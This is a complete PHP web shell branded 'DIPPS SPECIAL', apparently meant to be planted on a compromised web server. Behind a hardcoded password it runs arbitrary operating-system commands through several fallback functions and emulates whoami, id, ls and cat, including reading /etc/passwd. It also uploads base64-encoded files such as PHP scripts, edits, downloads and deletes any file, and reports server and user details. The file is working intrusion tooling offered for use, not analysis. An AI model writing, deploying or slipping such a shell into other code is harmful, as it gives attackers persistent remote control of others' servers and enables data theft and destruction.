<?php
// DIPPS SPECIAL — stable HMAC-cookie auth, base64 upload, minimal file manager.
// PHP 7.x / 8.x compatible, no external dependencies.
@ini_set('display_errors','0');
if(!function_exists('str_starts_with')){function str_starts_with($h,$n){return $n===''||strncmp($h,$n,strlen($n))===0;}}
if(!function_exists('str_contains')){function str_contains($h,$n){return $n===''||strpos($h,$n)!==false;}}

$PW     = 'icikuyur123';
$SELF   = __FILE__;
$DIR    = __DIR__;
$COOKIE = 'dipps_s';
$KEY    = hash('sha256', $PW.'|'.$SELF.'|'.$DIR.'|dipps-special-v1');

function kx_b64d($s){ return base64_decode((string)$s); }
function kx_b64e($s){ return base64_encode((string)$s); }
function kx_h($s){ return htmlspecialchars((string)$s, ENT_QUOTES, 'UTF-8'); }
function kx_https(){
    return (!empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] !== 'off')
        || (isset($_SERVER['SERVER_PORT']) && (int)$_SERVER['SERVER_PORT'] === 443)
        || (isset($_SERVER['HTTP_X_FORWARDED_PROTO']) && strtolower((string)$_SERVER['HTTP_X_FORWARDED_PROTO']) === 'https');
}
function kx_setcookie($name,$val,$exp){
    $secure = kx_https();
    if(PHP_VERSION_ID >= 70300){
        setcookie($name, $val, ['expires'=>$exp,'path'=>'/','secure'=>$secure,'httponly'=>true,'samesite'=>'Lax']);
    } else {
        setcookie($name, $val, $exp, '/', '', $secure, true);
    }
}
function kx_gate_css(){
    return '<!doctype html><html lang="en"><head><meta charset="utf-8"><title>DIPPS</title><style>
*{box-sizing:border-box}
body{font:12px/1.6 \'Courier New\',monospace;background:#000;color:#4fc3f7;margin:0;display:flex;align-items:center;justify-content:center;min-height:100vh}
body::before{content:\'\';position:fixed;inset:0;pointer-events:none;background:repeating-linear-gradient(0deg,transparent 0 2px,rgba(0,176,255,.03) 2px 4px)}
body::after{content:\'\';position:fixed;inset:0;pointer-events:none;background:radial-gradient(ellipse at center,transparent 55%,rgba(0,10,25,.7))}
.box{position:relative;width:min(92vw,400px);border:1px solid #0e4d7d;padding:34px 30px 30px;background:linear-gradient(180deg,#02131f,#000);box-shadow:0 0 40px rgba(0,176,255,.15),inset 0 0 30px rgba(0,176,255,.04)}
.box::before,.box::after,.box .cb::before,.box .cb::after{content:\'\';position:absolute;width:18px;height:18px;border:2px solid #00b0ff;filter:drop-shadow(0 0 5px rgba(0,176,255,.9))}
.box::before{top:-2px;left:-2px;border-right:0;border-bottom:0}
.box::after{top:-2px;right:-2px;border-left:0;border-bottom:0}
.box .cb::before{bottom:-2px;left:-2px;border-right:0;border-top:0}
.box .cb::after{bottom:-2px;right:-2px;border-left:0;border-top:0}
.brand{font-size:26px;font-weight:bold;letter-spacing:10px;text-align:center;margin:0 0 6px;background:linear-gradient(90deg,#00b0ff,#7fdcff 50%,#00b0ff);-webkit-background-clip:text;background-clip:text;color:transparent;animation:pulse 3s ease-in-out infinite}
@keyframes pulse{50%{filter:brightness(1.35) drop-shadow(0 0 14px rgba(0,176,255,.9))}}
.sub{color:#2a6b96;font-size:10px;letter-spacing:3px;text-align:center;margin-bottom:26px}
.sub.err{color:#ff5252}
input{width:100%;font:13px monospace;background:#010a14;color:#7fdcff;border:1px solid #0e4d7d;padding:9px 12px;margin-bottom:12px;border-radius:2px;letter-spacing:2px}
input:focus{outline:none;border-color:#00b0ff;box-shadow:0 0 12px rgba(0,176,255,.4)}
button{width:100%;font:bold 12px monospace;letter-spacing:4px;background:linear-gradient(180deg,#04304f,#02131f);color:#7fdcff;border:1px solid #0e4d7d;padding:10px;cursor:pointer;border-radius:2px}
button:hover{background:linear-gradient(180deg,#00b0ff,#046fa8);color:#000;box-shadow:0 0 16px rgba(0,176,255,.6)}
.foot{margin-top:20px;text-align:center;color:#1d4f73;font-size:9px;letter-spacing:3px}
</style></head><body>';
}
function kx_exec($cmd){
    $cmd=(string)$cmd; $o='';
    if(function_exists('shell_exec')){ $o=@shell_exec($cmd); }
    if(($o===null||$o==='') && function_exists('system')){ ob_start(); @system($cmd); $o=ob_get_clean(); }
    if(($o===null||$o==='') && function_exists('exec')){ $l=array(); @exec($cmd,$l); $o=implode("\n",$l); }
    if(($o===null||$o==='') && function_exists('passthru')){ ob_start(); @passthru($cmd); $o=ob_get_clean(); }
    if(($o===null||$o==='') && function_exists('popen')){ $h=@popen($cmd,'r'); if($h){ $o=stream_get_contents($h); pclose($h); } }
    $o=(string)$o;
    if(trim($o)!=='') return $o;

    $t=trim($cmd);
    if($t==='') return '';
    $parts=preg_split('/\s+/', $t, 2);
    $c0=strtolower(trim((string)$parts[0], "\"'"));
    $arg=isset($parts[1])?trim((string)$parts[1]):'';
    if(strlen($arg)>=2 && (($arg[0]==='"' && substr($arg,-1)==='"')||($arg[0]==="'" && substr($arg,-1)==="'"))){
        $arg=substr($arg,1,-1);
    }
    $get_uid=function_exists('posix_geteuid')?posix_geteuid():getmyuid();
    $get_name=function($uid){
        $n='';
        if(function_exists('posix_getpwuid')){ $pw=@posix_getpwuid($uid); if(is_array($pw)&&!empty($pw['name'])) $n=(string)$pw['name']; }
        if($n===''){ $pf=@file_get_contents('/etc/passwd'); if($pf){ foreach(explode("\n",$pf) as $l){ $a=explode(':',$l); if(isset($a[2])&&(string)$a[2]===(string)$uid){ $n=(string)$a[0]; break; } } } }
        if($n==='') $n=(string)get_current_user();
        return $n;
    };
    if($c0==='whoami'){
        $o=$get_name($get_uid);
    } elseif($c0==='id'){
        $u=$get_uid;
        $g=function_exists('posix_getegid')?posix_getegid():getmygid();
        $n=$get_name($u);
        $o="uid=$u($n) gid=$g($n) groups=$g($n)";
    } elseif($c0==='pwd'){
        $o=getcwd();
    } elseif($c0==='hostname'){
        $o=function_exists('gethostname')?(string)@gethostname():(string)@php_uname('n');
    } elseif($c0==='uname'){
        if(strpos($arg,'-a')!==false || strpos($arg,'--all')!==false) $o=(string)@php_uname('a');
        else $o=(string)@php_uname();
    } elseif($c0==='ls'){
        $dir=getcwd();
        if($arg!==''){
            $a_parts=preg_split('/\s+/', $arg);
            $rest=array();
            foreach($a_parts as $ap){ if($ap!=='' && $ap[0]!=='-') $rest[]=$ap; }
            if(!empty($rest)) $dir=$rest[0];
        }
        if(is_dir($dir)){
            $items=@scandir($dir);
            if(is_array($items)){
                $out=array();
                foreach($items as $it){ if($it==='.'||$it==='..') continue; $out[]=$it; }
                $o=implode("\n",$out);
            }
        }
    } elseif($c0==='cat'){
        if($arg!=='' && is_file($arg)){
            $data=@file_get_contents($arg);
            if($data!==false) $o=(string)$data;
        }
    }
    return (string)$o;
}

// ---------- auth ----------
$authed = false;
$ck = isset($_COOKIE[$COOKIE]) ? (string)$_COOKIE[$COOKIE] : '';
if($ck !== ''){
    $parts = explode('.', $ck, 2);
    if(count($parts) === 2 && ctype_digit($parts[0]) && (int)$parts[0] >= time() && hash_equals(hash_hmac('sha256',$parts[0],$KEY), $parts[1])){
        $authed = true;
    }
}
$login_err = '';
$given_k = null;
if(isset($_POST['k'])) $given_k = (string)$_POST['k'];
elseif(isset($_GET['k'])) $given_k = (string)$_GET['k'];
if($given_k !== null){
    if(hash_equals(hash('sha256',$PW), hash('sha256',$given_k))){
        $authed = true;
        $exp = time() + 86400 * 7;
        $sig = hash_hmac('sha256', (string)$exp, $KEY);
        kx_setcookie($COOKIE, $exp.'.'.$sig, $exp);
    } elseif(!$authed){
        $login_err = 'ACCESS DENIED';
    }
}
if(!$authed){
    $msg = $login_err !== '' ? $login_err : 'RESTRICTED AREA';
    echo kx_gate_css().'<div class="box"><span class="cb"></span>
<p class="brand">DIPPS</p><div class="sub'.($login_err!==''?' err':'').'">'.kx_h($msg).'</div>
<form method="post"><input type="password" name="k" placeholder="PASSWORD" autofocus><button>UNLOCK</button></form>
<div class="foot">SHELL LOCKED DON\'T TRY BYPASS</div></div></body></html>';
    exit;
}

// ---------- state ----------
$R = str_replace('\\','/', $DIR);
$p = isset($_REQUEST['p']) ? @kx_b64d($_REQUEST['p']) : $R;
if(!is_string($p) || !is_dir($p)) $p = $R;
$p = realpath($p) ?: $p;
$p = str_replace('\\','/', $p);

$flash = '';
$o = null;
$edit = null;

// ---------- actions ----------
if(isset($_POST['zb']) || isset($_POST['z'])){
    $cmd = isset($_POST['zb']) ? kx_b64d($_POST['zb']) : (string)($_POST['z'] ?? '');
    if($cmd !== '') $o = kx_exec($cmd);
}

$a = isset($_REQUEST['a']) ? (string)$_REQUEST['a'] : '';

if($_SERVER['REQUEST_METHOD']==='POST' && $a==='bu'){
    $rawfn = isset($_POST['fn']) ? (string)$_POST['fn'] : '';
    if($rawfn==='' || strpos($rawfn,'..')!==false || strpos($rawfn,'/')!==false || strpos($rawfn,'\\')!==false){
        $flash = 'UPLOAD FAILED — INVALID FILENAME';
    } else {
        $fn = basename($rawfn);
        if($fn==='' || $fn==='.' || $fn==='..'){
            $flash = 'UPLOAD FAILED — INVALID FILENAME';
        } else {
            $data = base64_decode((string)($_POST['xb'] ?? ''), true);
            if($data === false){ $flash = 'UPLOAD FAILED — INVALID BASE64'; }
            else {
                $target = $p.'/'.$fn;
                if(is_dir($target)){ $flash = 'UPLOAD FAILED — TARGET IS A DIRECTORY'; }
                else {
                    $n = @file_put_contents($target, $data);
                    if($n !== false){ @chmod($target, 0644); $flash = 'uploaded: '.$fn.' ('.$n.' bytes)'; }
                    else { $flash = 'UPLOAD FAILED — DIR NOT WRITABLE'; }
                }
            }
        }
    }
}

if($_SERVER['REQUEST_METHOD']==='POST' && $a==='s' && isset($_POST['t'])){
    $t = @kx_b64d($_POST['t']);
    $has_b64 = (isset($_POST['xb']) && ($_POST['xb'] !== '' || (isset($_POST['b64']) && $_POST['b64']==='1')));
    $data = $has_b64 ? base64_decode((string)$_POST['xb']) : (string)($_POST['x'] ?? '');
    if($data === false) $data = '';
    if(is_string($t) && $t !== '' && !is_dir($t)){
        $n = @file_put_contents($t, $data);
        if($n !== false){ $flash = 'saved: '.basename($t).' ('.$n.' bytes)'; }
        else { $flash = 'SAVE FAILED — PERMISSION'; }
    } else { $flash = 'SAVE FAILED — INVALID TARGET'; }
    if(is_string($t) && is_file($t)){
        $edit = ['t'=>kx_b64e($t), 'n'=>basename($t), 'c'=>@file_get_contents($t)];
    }
}

if($a==='d' && isset($_REQUEST['t'])){
    $t = @kx_b64d($_REQUEST['t']);
    if(is_string($t) && $t !== ''){
        if(is_dir($t)){
            $ok = @rmdir($t);
            $flash = $ok ? 'deleted dir: '.basename($t) : 'DELETE FAILED — DIR NOT EMPTY OR PERMISSION';
        } elseif(is_file($t)){
            $ok = @unlink($t);
            $flash = $ok ? 'deleted: '.basename($t) : 'DELETE FAILED — PERMISSION';
        } else { $flash = 'DELETE FAILED — NOT FOUND'; }
    } else { $flash = 'DELETE FAILED — INVALID TARGET'; }
}

if($a==='dl' && isset($_REQUEST['t'])){
    $t = @kx_b64d($_REQUEST['t']);
    if(is_string($t) && is_file($t)){
        header('Content-Type: application/octet-stream');
        header('Content-Disposition: attachment; filename="'.basename($t).'"');
        header('Content-Length: '.filesize($t));
        readfile($t);
        exit;
    }
    $flash = 'DOWNLOAD FAILED — NOT A FILE';
}

if($a==='e' && isset($_REQUEST['t'])){
    $t = @kx_b64d($_REQUEST['t']);
    if(is_string($t) && is_file($t)){
        $edit = ['t'=>isset($_REQUEST['t'])?(string)$_REQUEST['t']:kx_b64e($t), 'n'=>basename($t), 'c'=>@file_get_contents($t)];
    } else { $flash = 'EDIT FAILED — TARGET NOT FOUND'; }
}

// ---------- render ----------
$uid_txt = function_exists('posix_geteuid') ? posix_geteuid() : getmyuid();
?>
<!doctype html><html lang="en"><head><meta charset="utf-8"><title>DIPPS</title><style>
*{box-sizing:border-box}
body{font:12px/1.6 'Courier New',monospace;background:#000;color:#4fc3f7;margin:0;padding:0}
body::before{content:'';position:fixed;inset:0;z-index:9;pointer-events:none;background:repeating-linear-gradient(0deg,transparent 0 2px,rgba(0,176,255,.028) 2px 4px)}
body::after{content:'';position:fixed;inset:0;z-index:9;pointer-events:none;background:radial-gradient(ellipse at center,transparent 60%,rgba(0,10,25,.55))}
.wrap{position:relative;z-index:10;max-width:none;width:100%;min-height:100vh;display:flex;flex-direction:column;padding:14px 18px}
.hd{border:1px solid #0e4d7d;padding:14px 16px 12px;margin-bottom:14px;background:linear-gradient(180deg,#02131f 0%,#000 100%)}
.brand{font-size:22px;font-weight:bold;letter-spacing:8px;margin:0 0 4px;background:linear-gradient(90deg,#00b0ff,#7fdcff 50%,#00b0ff);-webkit-background-clip:text;background-clip:text;color:transparent}
.sub{color:#2a6b96;font-size:10px;letter-spacing:2px}
.sub b{color:#4fc3f7}
.prompt{display:flex;margin-bottom:14px;border:1px solid #0e4d7d;background:#02131f}
.prompt input[type=text]{flex:1;background:transparent;border:0;color:#7fdcff;padding:8px 10px;font:13px monospace}
.prompt button{border:0;border-left:1px solid #0e4d7d;background:linear-gradient(180deg,#04304f,#02131f);color:#7fdcff;padding:6px 18px;cursor:pointer;letter-spacing:2px;font:bold 12px monospace;width:auto}
pre{background:#010a14;border:1px solid #0e4d7d;border-left:3px solid #00b0ff;padding:10px 12px;overflow:auto;margin:0 0 14px;white-space:pre-wrap;word-break:break-all}
.path{border:1px solid #0e4d7d;background:linear-gradient(90deg,#02131f,#000);padding:7px 12px;margin-bottom:14px;font-size:12px}
.flash{padding:7px 12px;margin-bottom:14px;border-left:3px solid #57d98f;background:rgba(87,217,143,.08);color:#57d98f}
.flash.w{border-left-color:#ff5252;background:rgba(255,82,82,.08);color:#ff5252}
table{border-collapse:collapse;width:100%;border:1px solid #0e4d7d}
td,th{text-align:left;padding:6px 10px;border-bottom:1px solid #062033}
th{color:#00b0ff;font-size:10px;letter-spacing:2px;text-transform:uppercase;background:linear-gradient(180deg,#04304f,#02131f);border-bottom:1px solid #0e4d7d}
td.sz,td.dt{text-align:right;padding-right:16px}
a{color:#4fc3f7;text-decoration:none;border-bottom:1px dotted #2a6b96}
a:hover{color:#7fdcff}
.act{display:inline-block;padding:1px 7px;margin:0 1px;border:1px solid #0e4d7d;background:#02131f;font-size:10px;letter-spacing:1px;color:#4fc3f7;border-radius:2px}
.act.w{color:#ff5252;border-color:#3a1214}
input,textarea,button,select{font:12px monospace;background:#02131f;color:#4fc3f7;border:1px solid #0e4d7d;padding:4px 10px;border-radius:2px}
textarea{width:100%;height:340px;tab-size:4}
button{cursor:pointer}
button:hover{border-color:#00b0ff;color:#7fdcff;box-shadow:0 0 12px rgba(0,176,255,.5)}
.upload{display:flex;gap:8px;align-items:center;margin-bottom:14px;padding:10px;border:1px dashed #0e4d7d}
.edbar{display:flex;gap:10px;align-items:center;margin:14px 0 8px}
footer{margin-top:auto;padding-top:10px;border-top:1px solid #08263f;color:#1d4f73;font-size:10px;letter-spacing:2px;text-align:center}
</style></head><body><div class="wrap">
<div class="hd">
  <p class="brand">DIPPS</p>
  <div class="sub">SYSTEM <b><?=kx_h(@$_SERVER['SERVER_SOFTWARE'])?></b> · PHP <b><?=kx_h(PHP_VERSION)?></b> · OS <b><?=kx_h(PHP_OS)?></b> · UID <b><?=kx_h($uid_txt)?></b></div>
</div>
<?php if($flash!==''): ?><div class="flash<?php echo (stripos($flash,'FAIL')!==false?' w':''); ?>"><?=kx_h($flash)?></div><?php endif; ?>
<form method="post" class="prompt"><input type="hidden" name="p" value="<?=kx_h(kx_b64e($p))?>">
<span style="display:flex;align-items:center;padding:0 10px;font-size:11px;white-space:nowrap;border-right:1px solid #0e4d7d"><?=kx_h($p)?></span>
<input type="text" name="z" placeholder="&gt;_ type command, hit run" autocomplete="off"><button>RUN</button></form>
<?php if($o!==null): ?><pre><?=kx_h($o)?></pre><?php endif; ?>
<form method="post" id="upf" class="upload">
  <input type="hidden" name="a" value="bu"><input type="hidden" name="p" value="<?=kx_h(kx_b64e($p))?>">
  <input type="hidden" name="xb" id="xb">
  <input type="text" name="fn" id="fn" placeholder="filename.php" autocomplete="off">
  <input type="file" id="kf" onchange="kxPick(this)">
  <button type="submit">UPLOAD BASE64</button>
</form>
<div class="path">◈ <?=kx_h($p)?></div>
<?php if($edit!==null): ?>
<div class="edbar"><b>EDIT <?=kx_h($edit['n'])?></b><a class="act" href="?p=<?=kx_h(kx_b64e($p))?>">CLOSE</a></div>
<form method="post" id="edf">
  <input type="hidden" name="a" value="s"><input type="hidden" name="p" value="<?=kx_h(kx_b64e($p))?>">
  <input type="hidden" name="t" value="<?=kx_h($edit['t'])?>"><input type="hidden" name="b64" value="1"><input type="hidden" name="xb" id="edxb">
  <textarea name="x" id="edx"><?=kx_h($edit['c'])?></textarea>
  <br><button type="submit" onclick="return kxSave()">SAVE BASE64</button>
</form>
<?php endif; ?>
<table><thead><tr><th>NAME</th><th>SIZE</th><th>PERM</th><th>MTIME</th><th>ACTION</th></tr></thead><tbody>
<?php
$parent = dirname($p);
if($parent !== $p && is_dir($parent)){
    echo '<tr><td><a href="?p='.kx_h(kx_b64e($parent)).'">..</a></td><td class="sz">—</td><td>—</td><td class="dt">—</td><td>—</td></tr>';
}
$items = @scandir($p);
if(is_array($items)){
    $dirs=array(); $files=array();
    foreach($items as $it){ if($it==='.'||$it==='..') continue; $full=$p.'/'.$it; if(is_dir($full)) $dirs[]=$it; else $files[]=$it; }
    sort($dirs); sort($files);
    foreach(array_merge($dirs,$files) as $it){
        $full=$p.'/'.$it; $b64t=kx_b64e($full);
        $isDir=is_dir($full);
        $sz=$isDir?'—':@filesize($full);
        $perm=substr(sprintf('%o',@fileperms($full)),-4);
        $mt=@filemtime($full); $mt=$mt?date('Y-m-d H:i',$mt):'—';
        echo '<tr><td>';
        if($isDir){ echo '<a href="?p='.kx_h($b64t).'">'.kx_h($it).'/</a>'; }
        else { echo kx_h($it); }
        echo '</td><td class="sz">'.kx_h($sz).'</td><td>'.kx_h($perm).'</td><td class="dt">'.kx_h($mt).'</td><td>';
        if(!$isDir){
            echo '<a class="act" href="?p='.kx_h(kx_b64e($p)).'&a=e&t='.kx_h($b64t).'">EDIT</a>';
            echo '<a class="act" href="?p='.kx_h(kx_b64e($p)).'&a=dl&t='.kx_h($b64t).'">DOWNLOAD</a>';
            echo '<a class="act w" href="?p='.kx_h(kx_b64e($p)).'&a=d&t='.kx_h($b64t).'" onclick="return confirm(\'DELETE '.kx_h(addslashes($it)).'?\')">DELETE</a>';
        } else {
            echo '<a class="act w" href="?p='.kx_h(kx_b64e($p)).'&a=d&t='.kx_h($b64t).'" onclick="return confirm(\'DELETE EMPTY DIR '.kx_h(addslashes($it)).'?\')">DELETE</a>';
        }
        echo '</td></tr>';
    }
}
?>
</tbody></table>
<footer>DIPPS SPECIAL · kiji_special.php</footer>
</div>
<script>
function kxPick(inp){
  var f=inp.files&&inp.files[0]; if(!f) return;
  document.getElementById('fn').value=f.name;
  var r=new FileReader();
  r.onload=function(){ document.getElementById('xb').value=String(r.result).split(',')[1]||''; };
  r.readAsDataURL(f);
}
function kxSave(){
  try{ document.getElementById('edxb').value=btoa(unescape(encodeURIComponent(document.getElementById('edx').value))); return true; }catch(e){ alert('base64 encode failed'); return false; }
}
</script>
</body></html>
